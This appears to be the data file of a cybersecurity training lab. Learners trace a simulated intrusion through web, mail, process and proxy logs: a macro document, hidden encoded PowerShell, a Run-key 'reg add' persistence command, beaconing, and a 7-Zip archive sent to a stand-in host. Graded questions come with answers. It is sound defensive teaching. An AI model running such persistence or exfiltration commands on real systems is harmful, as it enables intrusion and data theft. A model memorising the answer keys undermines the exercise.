<li><strong>&quot;We cover 100 per cent.&quot;</strong> One technique can be done in ten ways. A rule that finds one of them leaves nine open. MITRE says itself that covering all techniques does not guarantee full protection, because there are attacks that nobody has written down yet.</li>
<li><strong>&quot;We follow the framework, therefore we are safe.&quot;</strong> A framework helps you to forget nothing. The work is still yours.</li>
</ol>
<p>And they change. ATT&amp;CK gets a new large version about twice a year, and numbers move. So always write down which version you used.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://attack.mitre.org/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK</a></li>
<li><a href="https://www.nist.gov/cyberframework" target="_blank" rel="noopener noreferrer">NIST Cybersecurity Framework</a></li>
<li><a href="https://www.cisecurity.org/controls" target="_blank" rel="noopener noreferrer">CIS Critical Security Controls</a></li>
<li><a href="https://d3fend.mitre.org/" target="_blank" rel="noopener noreferrer">MITRE D3FEND</a></li>
</ul>
`,module:"24-frameworks"},{schema_version:1,id:"02-kill-chain",title:"The cyber kill chain",summary:"An attack is no single moment. It is a row of steps, and each one needs the one before it. Follow one attack through the logs, from the first look at the website to the stolen contracts, and find out where the chain could have been broken.",track:"core",difficulty:"beginner",estimated_minutes:50,tags:["kill chain","logs","delivery","command and control","dwell time","defence in depth"],objectives:["Name the seven steps of the cyber kill chain in order","Find the trace of each step in a log","Work out how long an attacker stayed","Choose measures that break the chain at two places","Say where the model does not fit"],standards:{mitre_attack:["T1589.003","T1566.001","T1204.002","T1059.001","T1547.001","T1071.001","T1041"],nist:["SP 800-61r3"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["risk","frames"],apps:["lanes","terminal","board","dossier","files","guide"],open:["terminal"],banner:!1,notify:{title:"Contracts for sale",body:"Mary: Northgate Foods called. Somebody offers our contracts on the internet. Martin has collected the logs of the last ten days. It seems to have begun at the laptop of Tyler, 10.20.4.66. Can you find the whole story?",icon:"report"},files:[{path:"/home/learner/case/README",age:0,content:`web.log       requests to our public website, 9 and 10 November (time, address, page)
mail.log      incoming mails of 12 November
process.csv   programs that were started on the laptop of Tyler
proxy.log     web requests of the office, 12 and 17 November
              date, time, computer, method, address, status, bytes sent out

The office works from 06:00 to 20:00.
`},{path:"/home/learner/case/web.log",age:0,content:`192.0.2.90 - - [09/Nov/2026:06:55:28 +0000] "GET /jobs.html HTTP/1.1" 200 9242
192.0.2.37 - - [09/Nov/2026:07:15:42 +0000] "GET /jobs.html HTTP/1.1" 200 16468
192.0.2.112 - - [09/Nov/2026:07:20:45 +0000] "GET /img/crane.jpg HTTP/1.1" 200 13394
192.0.2.37 - - [09/Nov/2026:07:36:31 +0000] "GET /track HTTP/1.1" 200 19220
192.0.2.88 - - [09/Nov/2026:07:40:08 +0000] "GET /css/site.css HTTP/1.1" 200 2931
192.0.2.23 - - [09/Nov/2026:08:12:10 +0000] "GET /track HTTP/1.1" 200 16228
192.0.2.112 - - [09/Nov/2026:09:50:19 +0000] "GET /prices.html HTTP/1.1" 200 18576
192.0.2.23 - - [09/Nov/2026:10:09:21 +0000] "GET / HTTP/1.1" 200 12827
192.0.2.37 - - [09/Nov/2026:11:29:05 +0000] "GET /team.html HTTP/1.1" 200 10954
192.0.2.37 - - [09/Nov/2026:11:30:12 +0000] "GET /jobs.html HTTP/1.1" 200 7396
192.0.2.23 - - [09/Nov/2026:11:57:47 +0000] "GET /news.html HTTP/1.1" 200 16303
192.0.2.88 - - [09/Nov/2026:12:40:25 +0000] "GET /news.html HTTP/1.1" 200 22764
192.0.2.88 - - [09/Nov/2026:13:05:43 +0000] "GET /track HTTP/1.1" 200 8922
192.0.2.14 - - [09/Nov/2026:13:08:11 +0000] "GET /prices.html HTTP/1.1" 200 22119
192.0.2.90 - - [09/Nov/2026:13:23:53 +0000] "GET /news.html HTTP/1.1" 200 6285
192.0.2.90 - - [09/Nov/2026:13:24:43 +0000] "GET /css/site.css HTTP/1.1" 200 18482
192.0.2.23 - - [09/Nov/2026:13:29:50 +0000] "GET /track HTTP/1.1" 200 1011
192.0.2.23 - - [09/Nov/2026:13:50:48 +0000] "GET / HTTP/1.1" 200 10106
192.0.2.23 - - [09/Nov/2026:13:55:46 +0000] "GET / HTTP/1.1" 200 22950
192.0.2.140 - - [09/Nov/2026:14:10:31 +0000] "GET /news.html HTTP/1.1" 200 5438
192.0.2.51 - - [09/Nov/2026:14:16:32 +0000] "GET /contact.html HTTP/1.1" 200 19164
192.0.2.112 - - [09/Nov/2026:14:31:36 +0000] "GET /img/crane.jpg HTTP/1.1" 200 3283
192.0.2.23 - - [09/Nov/2026:16:20:19 +0000] "GET /css/site.css HTTP/1.1" 200 17427
192.0.2.51 - - [09/Nov/2026:16:34:41 +0000] "GET /img/crane.jpg HTTP/1.1" 200 18197
192.0.2.51 - - [09/Nov/2026:16:57:02 +0000] "GET /css/site.css HTTP/1.1" 200 18240
192.0.2.37 - - [09/Nov/2026:17:24:53 +0000] "GET /contact.html HTTP/1.1" 200 21135
192.0.2.112 - - [09/Nov/2026:18:11:47 +0000] "GET /css/site.css HTTP/1.1" 200 8900
192.0.2.37 - - [09/Nov/2026:18:14:54 +0000] "GET /contact.html HTTP/1.1" 200 15694
192.0.2.14 - - [09/Nov/2026:18:45:18 +0000] "GET /jobs.html HTTP/1.1" 200 21422
192.0.2.51 - - [09/Nov/2026:19:05:03 +0000] "GET / HTTP/1.1" 200 11214
192.0.2.88 - - [09/Nov/2026:19:14:18 +0000] "GET /css/site.css HTTP/1.1" 200 19762
192.0.2.88 - - [09/Nov/2026:19:18:17 +0000] "GET /contact.html HTTP/1.1" 200 7180
192.0.2.112 - - [09/Nov/2026:19:46:00 +0000] "GET / HTTP/1.1" 200 6520
192.0.2.90 - - [09/Nov/2026:19:56:15 +0000] "GET / HTTP/1.1" 200 900
192.0.2.14 - - [09/Nov/2026:20:16:59 +0000] "GET /img/crane.jpg HTTP/1.1" 200 13011
198.51.100.61 - - [09/Nov/2026:22:14:03 +0000] "GET /team.html HTTP/1.1" 200 20646
198.51.100.61 - - [09/Nov/2026:22:14:41 +0000] "GET /contact.html HTTP/1.1" 200 16477
198.51.100.61 - - [09/Nov/2026:22:15:20 +0000] "GET /jobs.html HTTP/1.1" 200 21205
198.51.100.61 - - [09/Nov/2026:22:16:02 +0000] "GET /news.html HTTP/1.1" 200 2330
198.51.100.61 - - [09/Nov/2026:22:16:55 +0000] "GET /press/new-crane-2026.html HTTP/1.1" 200 5081
192.0.2.14 - - [10/Nov/2026:06:06:10 +0000] "GET /news.html HTTP/1.1" 200 22707
192.0.2.88 - - [10/Nov/2026:06:14:17 +0000] "GET /jobs.html HTTP/1.1" 200 6156
192.0.2.88 - - [10/Nov/2026:06:15:22 +0000] "GET /contact.html HTTP/1.1" 200 12132
192.0.2.140 - - [10/Nov/2026:07:05:22 +0000] "GET /jobs.html HTTP/1.1" 200 22394
192.0.2.37 - - [10/Nov/2026:07:12:33 +0000] "GET /track HTTP/1.1" 200 10031
192.0.2.23 - - [10/Nov/2026:07:38:40 +0000] "GET /css/site.css HTTP/1.1" 200 14735
192.0.2.51 - - [10/Nov/2026:08:07:41 +0000] "GET /news.html HTTP/1.1" 200 7054
192.0.2.88 - - [10/Nov/2026:08:28:21 +0000] "GET /contact.html HTTP/1.1" 200 22010
192.0.2.51 - - [10/Nov/2026:09:58:45 +0000] "GET /css/site.css HTTP/1.1" 200 4985
192.0.2.140 - - [10/Nov/2026:10:15:18 +0000] "GET /news.html HTTP/1.1" 200 8479
192.0.2.140 - - [10/Nov/2026:10:33:54 +0000] "GET /news.html HTTP/1.1" 200 15124
192.0.2.140 - - [10/Nov/2026:10:43:41 +0000] "GET /jobs.html HTTP/1.1" 200 21265
192.0.2.51 - - [10/Nov/2026:10:47:40 +0000] "GET /news.html HTTP/1.1" 200 10620
192.0.2.112 - - [10/Nov/2026:11:11:38 +0000] "GET /contact.html HTTP/1.1" 200 7488
192.0.2.112 - - [10/Nov/2026:11:28:30 +0000] "GET /contact.html HTTP/1.1" 200 16544
192.0.2.37 - - [10/Nov/2026:11:30:05 +0000] "GET /team.html HTTP/1.1" 200 8363
192.0.2.112 - - [10/Nov/2026:11:53:14 +0000] "GET /css/site.css HTTP/1.1" 200 8056
192.0.2.23 - - [10/Nov/2026:12:39:01 +0000] "GET /contact.html HTTP/1.1" 200 9688
192.0.2.51 - - [10/Nov/2026:13:04:12 +0000] "GET /img/crane.jpg HTTP/1.1" 200 15128
192.0.2.51 - - [10/Nov/2026:13:58:00 +0000] "GET /jobs.html HTTP/1.1" 200 5872
192.0.2.14 - - [10/Nov/2026:14:44:31 +0000] "GET /track HTTP/1.1" 200 17401
192.0.2.140 - - [10/Nov/2026:15:36:51 +0000] "GET /css/site.css HTTP/1.1" 200 19393
192.0.2.90 - - [10/Nov/2026:15:40:45 +0000] "GET /track HTTP/1.1" 200 20654
192.0.2.140 - - [10/Nov/2026:15:51:33 +0000] "GET /news.html HTTP/1.1" 200 8506
192.0.2.37 - - [10/Nov/2026:16:24:26 +0000] "GET /css/site.css HTTP/1.1" 200 17986
192.0.2.51 - - [10/Nov/2026:16:39:08 +0000] "GET /prices.html HTTP/1.1" 200 4700
192.0.2.51 - - [10/Nov/2026:16:39:47 +0000] "GET /css/site.css HTTP/1.1" 200 9928
192.0.2.51 - - [10/Nov/2026:16:46:11 +0000] "GET /contact.html HTTP/1.1" 200 4556
192.0.2.23 - - [10/Nov/2026:16:50:34 +0000] "GET /css/site.css HTTP/1.1" 200 1243
192.0.2.37 - - [10/Nov/2026:18:29:44 +0000] "GET / HTTP/1.1" 200 5039
192.0.2.51 - - [10/Nov/2026:18:31:08 +0000] "GET /css/site.css HTTP/1.1" 200 12674
192.0.2.37 - - [10/Nov/2026:19:11:07 +0000] "GET /prices.html HTTP/1.1" 200 19674
192.0.2.88 - - [10/Nov/2026:19:56:10 +0000] "GET /track HTTP/1.1" 200 14415
192.0.2.51 - - [10/Nov/2026:20:11:10 +0000] "GET /contact.html HTTP/1.1" 200 5553
192.0.2.88 - - [10/Nov/2026:20:21:50 +0000] "GET /prices.html HTTP/1.1" 200 18068
`},{path:"/home/learner/case/mail.log",age:0,content:`2026-11-12 07:12:40 from=news@harbour-authority.example to=all@harbourline.lab subject="Tide tables for December" attachment=- result=delivered
2026-11-12 07:55:03 from=orders@keller-ropes.example to=paige@harbourline.lab subject="Order 5533" attachment=order-5533.pdf result=delivered
2026-11-12 08:02:19 from=office@seaham.example to=mary@harbourline.lab subject="Meeting in December" attachment=agenda.pdf result=delivered
2026-11-12 08:09:12 from=win@prize-draw.example to=owen@harbourline.lab subject="You have won" attachment=prize.zip result=rejected
2026-11-12 08:15:55 from=lunch@canteen.example to=all@harbourline.lab subject="Menu of the week" attachment=menu.pdf result=delivered
2026-11-12 08:30:11 from=booking@northgate-foods.example to=paige@harbourline.lab subject="Two more pallets" attachment=- result=delivered
2026-11-12 08:41:07 from=info@crane-parts.example to=tyler@harbourline.lab subject="Delivery note 4471 for your crane" attachment=delivery-note-4471.docm result=delivered
2026-11-12 08:58:46 from=post@bay-bank.example to=lily@harbourline.lab subject="Statement 11/2026" attachment=statement.pdf result=delivered
2026-11-12 09:20:30 from=office@moorfield.example to=tyler@harbourline.lab subject="Rent for the second crane" attachment=offer.pdf result=delivered
`},{path:"/home/learner/case/process.csv",age:0,content:`time,user,parent,program,command
2026-11-12 08:31:02,tyler,explorer.exe,mailbox.exe,mailbox.exe
2026-11-12 08:33:40,tyler,explorer.exe,tidebrowser.exe,tidebrowser.exe
2026-11-12 08:52:21,tyler,mailbox.exe,docwriter.exe,docwriter.exe C:\\Users\\tyler\\Downloads\\delivery-note-4471.docm
2026-11-12 08:52:30,tyler,docwriter.exe,powershell.exe,powershell.exe -w hidden -enc (long text)
2026-11-12 08:52:44,tyler,powershell.exe,tidesvc.exe,C:\\Users\\tyler\\AppData\\Roaming\\tide\\tidesvc.exe
2026-11-12 08:52:51,tyler,tidesvc.exe,reg.exe,reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v TideSync /d C:\\Users\\tyler\\AppData\\Roaming\\tide\\tidesvc.exe
2026-11-12 09:10:12,tyler,explorer.exe,shipsync.exe,shipsync.exe
2026-11-17 19:22:05,tyler,tidesvc.exe,7z.exe,7z.exe a C:\\Users\\tyler\\AppData\\Roaming\\tide\\d.7z X:\\contracts
`},{path:"/home/learner/case/proxy.log",age:0,content:`2026-11-12 07:09:41 10.20.4.55 GET http://www.keller-ropes.example/shop 200 340
2026-11-12 07:22:58 10.20.4.71 GET http://weather.example/bay 200 600
2026-11-12 07:26:29 10.20.4.66 GET http://news.example/ 200 645
2026-11-12 08:13:54 10.20.4.31 GET http://news.example/ 200 489
2026-11-12 08:43:10 10.20.4.31 GET http://maps.example/route 200 742
2026-11-12 08:47:02 10.20.4.31 GET http://maps.example/route 200 463
2026-11-12 08:53:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-12 09:03:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-12 09:06:43 10.20.4.52 GET http://www.harbour-authority.example/tides 200 308
2026-11-12 09:13:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-12 09:13:18 10.20.4.31 GET http://www.keller-ropes.example/shop 200 539
2026-11-12 09:15:38 10.20.4.31 GET http://www.keller-ropes.example/shop 200 462
2026-11-12 09:23:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-12 09:33:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-12 09:38:20 10.20.4.71 GET http://www.harbour-authority.example/tides 200 419
2026-11-12 09:43:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-12 09:48:18 10.20.4.31 GET http://news.example/ 200 252
2026-11-12 09:53:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-12 10:03:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-12 10:13:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-12 10:23:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-12 10:33:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-12 10:43:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-12 10:46:10 10.20.4.66 GET http://www.keller-ropes.example/shop 200 839
2026-11-12 10:53:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-12 10:58:30 10.20.4.55 GET http://www.northgate-foods.example/orders 200 777
2026-11-12 10:58:34 10.20.4.58 GET http://www.harbour-authority.example/tides 200 233
2026-11-12 11:01:50 10.20.4.52 GET http://www.harbour-authority.example/tides 200 677
2026-11-12 11:03:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-12 11:04:42 10.20.4.52 GET http://maps.example/route 200 473
2026-11-12 11:07:41 10.20.4.55 GET http://www.northgate-foods.example/orders 200 706
2026-11-12 11:13:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-12 11:23:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-12 11:25:03 10.20.4.55 GET http://news.example/ 200 390
2026-11-12 11:33:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-12 11:43:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-12 11:53:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-12 12:16:02 10.20.4.55 GET http://weather.example/bay 200 452
2026-11-12 12:46:38 10.20.4.66 GET http://news.example/ 200 581
2026-11-12 12:48:16 10.20.4.71 GET http://www.northgate-foods.example/orders 200 760
2026-11-12 12:49:56 10.20.4.58 GET http://weather.example/bay 200 800
2026-11-12 13:07:17 10.20.4.52 GET http://weather.example/bay 200 652
2026-11-12 13:10:23 10.20.4.31 GET http://maps.example/route 200 787
2026-11-12 13:15:53 10.20.4.52 GET http://maps.example/route 200 689
2026-11-12 13:17:23 10.20.4.71 GET http://www.harbour-authority.example/tides 200 298
2026-11-12 13:24:26 10.20.4.66 GET http://www.harbour-authority.example/tides 200 616
2026-11-12 13:27:33 10.20.4.58 GET http://www.harbour-authority.example/tides 200 469
2026-11-12 13:52:53 10.20.4.58 GET http://news.example/ 200 286
2026-11-12 13:56:10 10.20.4.52 GET http://www.keller-ropes.example/shop 200 277
2026-11-12 14:00:52 10.20.4.52 GET http://www.harbour-authority.example/tides 200 770
2026-11-12 14:16:20 10.20.4.31 GET http://weather.example/bay 200 517
2026-11-12 14:25:06 10.20.4.55 GET http://www.harbour-authority.example/tides 200 204
2026-11-12 14:30:42 10.20.4.52 GET http://www.northgate-foods.example/orders 200 298
2026-11-12 15:36:28 10.20.4.52 GET http://www.northgate-foods.example/orders 200 632
2026-11-12 15:58:18 10.20.4.71 GET http://weather.example/bay 200 444
2026-11-12 16:05:57 10.20.4.71 GET http://weather.example/bay 200 884
2026-11-12 16:14:43 10.20.4.52 GET http://weather.example/bay 200 539
2026-11-12 17:20:08 10.20.4.52 GET http://weather.example/bay 200 589
2026-11-12 17:20:10 10.20.4.71 GET http://maps.example/route 200 206
2026-11-12 17:35:15 10.20.4.52 GET http://weather.example/bay 200 415
2026-11-12 17:56:55 10.20.4.58 GET http://www.northgate-foods.example/orders 200 212
2026-11-12 18:16:04 10.20.4.71 GET http://news.example/ 200 889
2026-11-12 18:34:22 10.20.4.71 GET http://www.keller-ropes.example/shop 200 328
2026-11-12 18:48:53 10.20.4.55 GET http://weather.example/bay 200 751
2026-11-12 18:51:26 10.20.4.52 GET http://www.northgate-foods.example/orders 200 455
2026-11-17 07:06:40 10.20.4.52 GET http://news.example/ 200 191
2026-11-17 07:12:09 10.20.4.31 GET http://www.harbour-authority.example/tides 200 822
2026-11-17 07:16:21 10.20.4.66 GET http://www.keller-ropes.example/shop 200 728
2026-11-17 07:19:31 10.20.4.31 GET http://weather.example/bay 200 454
2026-11-17 07:38:21 10.20.4.31 GET http://www.northgate-foods.example/orders 200 354
2026-11-17 07:39:53 10.20.4.58 GET http://news.example/ 200 220
2026-11-17 08:14:37 10.20.4.31 GET http://news.example/ 200 758
2026-11-17 08:20:28 10.20.4.71 GET http://maps.example/route 200 639
2026-11-17 08:36:00 10.20.4.31 GET http://news.example/ 200 502
2026-11-17 08:46:40 10.20.4.66 GET http://news.example/ 200 272
2026-11-17 08:56:59 10.20.4.58 GET http://www.northgate-foods.example/orders 200 295
2026-11-17 09:05:59 10.20.4.52 GET http://news.example/ 200 374
2026-11-17 09:30:44 10.20.4.58 GET http://www.northgate-foods.example/orders 200 852
2026-11-17 09:46:12 10.20.4.71 GET http://www.northgate-foods.example/orders 200 275
2026-11-17 09:59:27 10.20.4.71 GET http://www.harbour-authority.example/tides 200 228
2026-11-17 10:13:17 10.20.4.58 GET http://www.keller-ropes.example/shop 200 234
2026-11-17 10:15:19 10.20.4.55 GET http://maps.example/route 200 740
2026-11-17 10:38:50 10.20.4.52 GET http://www.harbour-authority.example/tides 200 347
2026-11-17 11:06:41 10.20.4.71 GET http://www.keller-ropes.example/shop 200 729
2026-11-17 11:14:15 10.20.4.52 GET http://www.harbour-authority.example/tides 200 408
2026-11-17 11:14:18 10.20.4.58 GET http://www.northgate-foods.example/orders 200 473
2026-11-17 11:35:18 10.20.4.55 GET http://www.harbour-authority.example/tides 200 482
2026-11-17 11:46:55 10.20.4.58 GET http://www.northgate-foods.example/orders 200 340
2026-11-17 11:48:33 10.20.4.52 GET http://www.harbour-authority.example/tides 200 309
2026-11-17 11:49:56 10.20.4.31 GET http://maps.example/route 200 498
2026-11-17 12:47:38 10.20.4.58 GET http://maps.example/route 200 689
2026-11-17 12:53:07 10.20.4.55 GET http://weather.example/bay 200 607
2026-11-17 13:08:22 10.20.4.55 GET http://news.example/ 200 853
2026-11-17 13:26:22 10.20.4.66 GET http://www.northgate-foods.example/orders 200 617
2026-11-17 13:28:09 10.20.4.55 GET http://www.harbour-authority.example/tides 200 604
2026-11-17 13:42:15 10.20.4.58 GET http://maps.example/route 200 641
2026-11-17 15:16:34 10.20.4.71 GET http://www.keller-ropes.example/shop 200 877
2026-11-17 15:28:21 10.20.4.71 GET http://weather.example/bay 200 647
2026-11-17 15:37:45 10.20.4.55 GET http://www.keller-ropes.example/shop 200 783
2026-11-17 16:11:17 10.20.4.52 GET http://weather.example/bay 200 582
2026-11-17 16:16:35 10.20.4.31 GET http://news.example/ 200 378
2026-11-17 16:38:46 10.20.4.52 GET http://weather.example/bay 200 223
2026-11-17 16:44:18 10.20.4.55 GET http://www.harbour-authority.example/tides 200 854
2026-11-17 16:49:01 10.20.4.58 GET http://www.harbour-authority.example/tides 200 784
2026-11-17 17:03:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-17 17:13:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-17 17:20:05 10.20.4.58 GET http://maps.example/route 200 816
2026-11-17 17:23:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-17 17:33:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-17 17:38:07 10.20.4.66 GET http://maps.example/route 200 842
2026-11-17 17:43:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-17 17:53:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-17 18:03:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-17 18:04:13 10.20.4.55 GET http://www.keller-ropes.example/shop 200 540
2026-11-17 18:13:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-17 18:17:55 10.20.4.31 GET http://www.northgate-foods.example/orders 200 660
2026-11-17 18:23:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-17 18:23:52 10.20.4.58 GET http://weather.example/bay 200 274
2026-11-17 18:33:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-17 18:36:36 10.20.4.55 GET http://www.northgate-foods.example/orders 200 780
2026-11-17 18:37:50 10.20.4.66 GET http://maps.example/route 200 351
2026-11-17 18:43:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-17 18:53:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-17 19:03:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-17 19:13:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-17 19:23:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-17 19:31:12 10.20.4.66 POST http://cdn.tide-update.example/u 200 48210112
2026-11-17 19:33:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-17 19:43:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
2026-11-17 19:53:10 10.20.4.66 POST http://cdn.tide-update.example/c 200 312
`}],frames:{lanes:[{id:"order",title:"The seven steps",lead:"Put the seven steps of the cyber kill chain into the right order.",cols:[{id:"1",t:"First"},{id:"2",t:"Second"},{id:"3",t:"Third"},{id:"4",t:"Fourth"},{id:"5",t:"Fifth"},{id:"6",t:"Sixth"},{id:"7",t:"Seventh"}],no:"Ask yourself what must have happened already, before this step is possible.",cards:[{id:"c2",t:"Command and control",sub:"The program asks its master for orders",want:"6",no:{"7":"First he needs the connection, then he can do what he came for.",any:"The program must be installed before it can ask for orders."}},{id:"deliver",t:"Delivery",sub:"The weapon travels to the victim",want:"3"},{id:"act",t:"Actions on objectives",sub:"He does what he came for",want:"7"},{id:"recon",t:"Reconnaissance",sub:"He collects information",want:"1"},{id:"install",t:"Installation",sub:"He settles in, to survive a restart",want:"5",no:{"4":"First his code must run at all. Then it can settle in.",any:"His code runs already, but he has no connection yet."}},{id:"weapon",t:"Weaponization",sub:"He builds the weapon, at home",want:"2",no:"He knows whom he wants to attack. What must he build before he can send something?"},{id:"exploit",t:"Exploitation",sub:"His code runs for the first time",want:"4",no:{"5":"It has to run first. Settling in comes after that.",any:"The file has arrived. What happens in the moment when somebody opens it?"}}]},{id:"events",title:"Our case",lead:"Eight pieces of the case. Put each one to its step.",cols:[{id:"recon",t:"Reconnaissance"},{id:"weapon",t:"Weaponization"},{id:"deliver",t:"Delivery"},{id:"exploit",t:"Exploitation"},{id:"install",t:"Installation"},{id:"c2",t:"Command and control"},{id:"act",t:"Actions on objectives"}],cards:[{id:"team",t:"9 Nov, 22:14",sub:"Somebody reads the page with our team, and the page about the new crane",want:"recon"},{id:"made",t:"11 Nov, 23:05",sub:"Properties of the file delivery-note-4471.docm: made on this evening, not by us",want:"weapon",no:"This happened on the computer of the attacker, before he sent anything. We only know it from the properties of the file."},{id:"mail",t:"12 Nov, 08:41",sub:"The mail of info@crane-parts.example reaches Tyler",want:"deliver"},{id:"ps",t:"12 Nov, 08:52:30",sub:"DocWriter starts PowerShell",want:"exploit",no:"Before this moment it was only a file. Now code of the attacker runs for the first time."},{id:"run",t:"12 Nov, 08:52:51",sub:"A Run key starts tidesvc.exe at every sign-in",want:"install",no:"What is a Run key good for? For coming back after a restart."},{id:"beat",t:"12 Nov, from 08:53",sub:"Every ten minutes a small request to cdn.tide-update.example",want:"c2",no:"Only 312 bytes. Nothing is stolen here. The program asks: is there anything to do?"},{id:"pack",t:"17 Nov, 19:22",sub:"7-Zip packs the folder contracts",want:"act"},{id:"out",t:"17 Nov, 19:31",sub:"48 megabytes leave the house",want:"act",no:"It uses the same way as the orders, but now he does what he came for."}]}]},risk:{board:{budget:4500,controls:[{id:"names",name:"Take the names off the website",cost:200,about:"No more names and mail addresses on the page with the team."},{id:"macro",name:"Block macros in files from outside",cost:300,about:"DocWriter does not run them any more."},{id:"usb",name:"Switch off USB sticks",cost:400,about:"Only sticks of the company work."},{id:"proxy",name:"Block unknown and new domains",cost:1500,about:"The proxy lets through only domains that are known and older than a month."},{id:"allow",name:"Only allowed programs may start",cost:2600,about:"A program that is not on the list does not run, wherever it comes from."},{id:"camera",name:"A camera at the gate",cost:1200,about:"Records everybody who comes in."}],incidents:[{id:"mail",name:"The same trick again",month:2,steps:["Reconnaissance","Weaponization","Delivery","Exploitation","Installation","Command and control","Actions on objectives"],stop:{macro:3,allow:4,proxy:5},loss:6e4},{id:"stick",name:"A USB stick in the car park",month:5,steps:["Reconnaissance","Weaponization","Delivery","Exploitation","Installation","Command and control","Actions on objectives"],stop:{usb:2,allow:4,proxy:5},loss:6e4},{id:"page",name:"A false download page",month:9,steps:["Reconnaissance","Weaponization","Delivery","Exploitation","Installation","Command and control","Actions on objectives"],stop:{proxy:2,allow:4},loss:6e4}]},dossier:{title:"Does the chain fit?",judge:"Your judgement",empty:"Choose a case.",items:[{id:"insider",name:"A colleague who leaves",sub:"The customer list on a private stick",tabs:[{t:"What happened",body:"Dylan has worked in the sales office for four years. He will go to a competitor in January. On Friday he copied the customer list, with his normal rights, to his private stick."}],ask:[{id:"d",label:"Which steps can you find?",options:["All seven, like in every attack","Only the last one, the action. He did not need the others","Only the delivery, because of the stick"],want:["Only the last one, the action. He did not need the others"],yes:"He has an account, a key to the building and the trust of the others. A model of breaking in does not fit somebody who is already inside.",no:"Did he have to break in, install something or call home?"}]},{id:"cloud",name:"A password from a leak",sub:"Sign-in to the mail service",tabs:[{t:"What happened",body:"A stranger found the mail address and the password of Lily in the leak of a shop. He signed in to the mail service on the internet with them, and read for two weeks."}],ask:[{id:"d",label:"What is special here?",options:["He built the weapon in the mail service","No weapon, no malware, no installation. A valid password was enough","The chain fits exactly, step by step"],want:["No weapon, no malware, no installation. A valid password was enough"],yes:"The chain was made in 2011 for attacks with malware against an inner network. Accounts in the cloud were no large subject then.",no:"Look for a file, a program, an installation. Is there one?"}]},{id:"detail",name:"Two attacks with the same steps",sub:"Installation in both cases",tabs:[{t:"What happened",body:`Case 1: the program comes back through a Run key.

Case 2: the program comes back through a scheduled task.

Martin wants to write an alarm for both.`}],ask:[{id:"d",label:"Does the kill chain help him with that?",options:["Yes, both are called installation, so one alarm is enough","No, installation says nothing about how it was done","No, because scheduled tasks are always harmless"],want:["No, installation says nothing about how it was done"],yes:"The chain tells you how far somebody got. For the how you need ATT&CK. That is the next lab.",no:"Would an alarm for Run keys notice a scheduled task?"}]}]}}},checks:[{id:"order",title:"Put the seven steps into the right order: **Sorting Board**, first board",type:"simulated_state",condition:"lane.order == ok",see:{t:"Seven steps",id:"s-seven-steps"},near:[{k:"if",cond:"lane.order.n >= 5",html:"Two cards have changed places. Look at the red ones."},{k:"if",cond:"lane.order.exploit == 5",html:"Installation means that he settles in. For that his code must run already."}],hints:["Take a card and then choose a column, or drag it.","He collects information, builds, sends. Then somebody opens it. And then?","Reconnaissance, Weaponization, Delivery, Exploitation, Installation, Command and control, Actions on objectives."],learnHtml:"Before you look into the logs, you need the map. Each step is only possible when the one before it has succeeded. So do not try to remember the order. Think it through: what must have happened already?",answer:{steps:["Reconnaissance, Weaponization, Delivery, Exploitation, Installation, Command and control, Actions on objectives."]},titleHtml:"Put the seven steps into the right order: <strong>Sorting Board</strong>, first board"},{id:"recon",title:"**Reconnaissance.** In the night of 9 November, long after the office had closed, somebody read five pages of the website. From which address?",detail:"`~/case/web.log`",type:"answer_submitted",prompt:"IP address",accept:["198.51.100.61"],see:{t:"Reading the traces",id:"s-reading-the-traces"},near:[{k:"ans",v:"192.0.2.37",html:"This visitor read the page with the team as well, but at noon. Look at the night of the 9th."},{k:"prog",name:"grep"}],hints:["The time stands in the brackets: day, month, year, hour.","<code>grep &#39;09/Nov/2026:22&#39; ~/case/web.log</code>","All five lines come from <strong>198.51.100.61</strong>."],learnHtml:"Everybody may read a website, and that is no attack. But at 22 o&#39;clock most customers of a shipping company are asleep, and five pages in three minutes is quick. Look at the hours in the log.",answer:{v:"198.51.100.61"},titleHtml:"<strong>Reconnaissance.</strong> In the night of 9 November, long after 